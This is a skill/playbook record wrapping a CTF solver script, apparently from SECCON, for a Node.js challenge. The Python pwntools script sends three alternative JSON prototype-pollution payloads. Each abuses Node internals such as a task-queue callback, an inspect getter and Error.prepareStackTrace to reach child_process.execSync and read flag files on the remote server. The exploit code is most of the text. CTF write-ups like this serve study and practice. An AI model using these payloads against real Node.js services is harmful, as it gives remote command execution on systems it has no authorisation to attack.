---
id: script-solver-1f51ba
name: solver (c4c197)
description: # Solution 1: # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/fixed_queue.js#L81 # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/process/task_queues.js#L77 # Solution 2:
category: misc
triggers: [solver, miscellaneous, node.js]
tools: [pwntools]
artifacts: [.log]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-a9c90cf1fe0d
source_type: script
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# solver

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `jesusgavancho-my-ctf-challenges-a9c90cf1fe0d.json` (`TECH-9821155129301A20`)
**Source validation:** `imported`

## When to use

- solver
- miscellaneous
- Node.js

## Steps

### 1. Review the documented script

# Solution 1: # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/fixed_queue.js#L81 # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/process/task_queues.js#L77 # Solution 2:

**Expected:** The script's inputs and assumptions match the target.

### 2. solver

Run the documented solver script with challenge-specific values.

```python
import os
import pwn
import json

io = pwn.remote(os.getenv("SECCON_HOST"), os.getenv("SECCON_PORT"))

command = "cat /flag-*.txt"

def solve1() -> str:
    # Solution 1:
    return json.dumps({
        "__proto__": {
            # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/fixed_queue.js#L81
            # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/process/task_queues.js#L77
            "1": {
                "callback": {
                    "__custom__": True,
                    "type": "Function",
                    "args": [
                        f"console.log(global.process.mainModule.require('child_process').execSync('{command}').toString())"
                    ],
                },
            },
        },
    })

def solve2() -> str:
    # Solution 2:
    return json.dumps({
        "__proto__": {
            # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/util/inspect.js#L1064
            "circular": {
                "get": {
                    "__custom__": True,
                    "type": "Function",
                    "args": [
                        f"console.log(global.process.mainModule.require('child_process').execSync('{command}').toString())"
                    ],
                },
            },
            # ref. https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Error/cause
            "cause": 1,
        },
        # Cause an error
        "toString": {
            "caller": {},
        },
    })

def solve3() -> str:
    # Solution 3:
    return json.dumps({
        "__proto__": {
            # ref. https://github.com/nodejs/node/blob/v20.6.0/lib/internal/errors.js#L140
            "prepareStackTrace": {
                "__custom__": True,
                "type": "Function",
                "args": [
                    f"console.log(global.process.mainModule.require('child_process').execSync('{command}').toString())"
                ],

            },
        },
        # Cause an error
        "toString": {
            "caller": {},
        },
    })

input_str = solve1()
# input_str = solve2()
# input_str = solve3()

io.sendlineafter(b"Input your JSON: ", input_str.encode())
print(io.recvall().decode())
```

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`SECCON_HOST`, `SECCON_PORT`, `L81`, `L77`, `L1064`, `L140`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
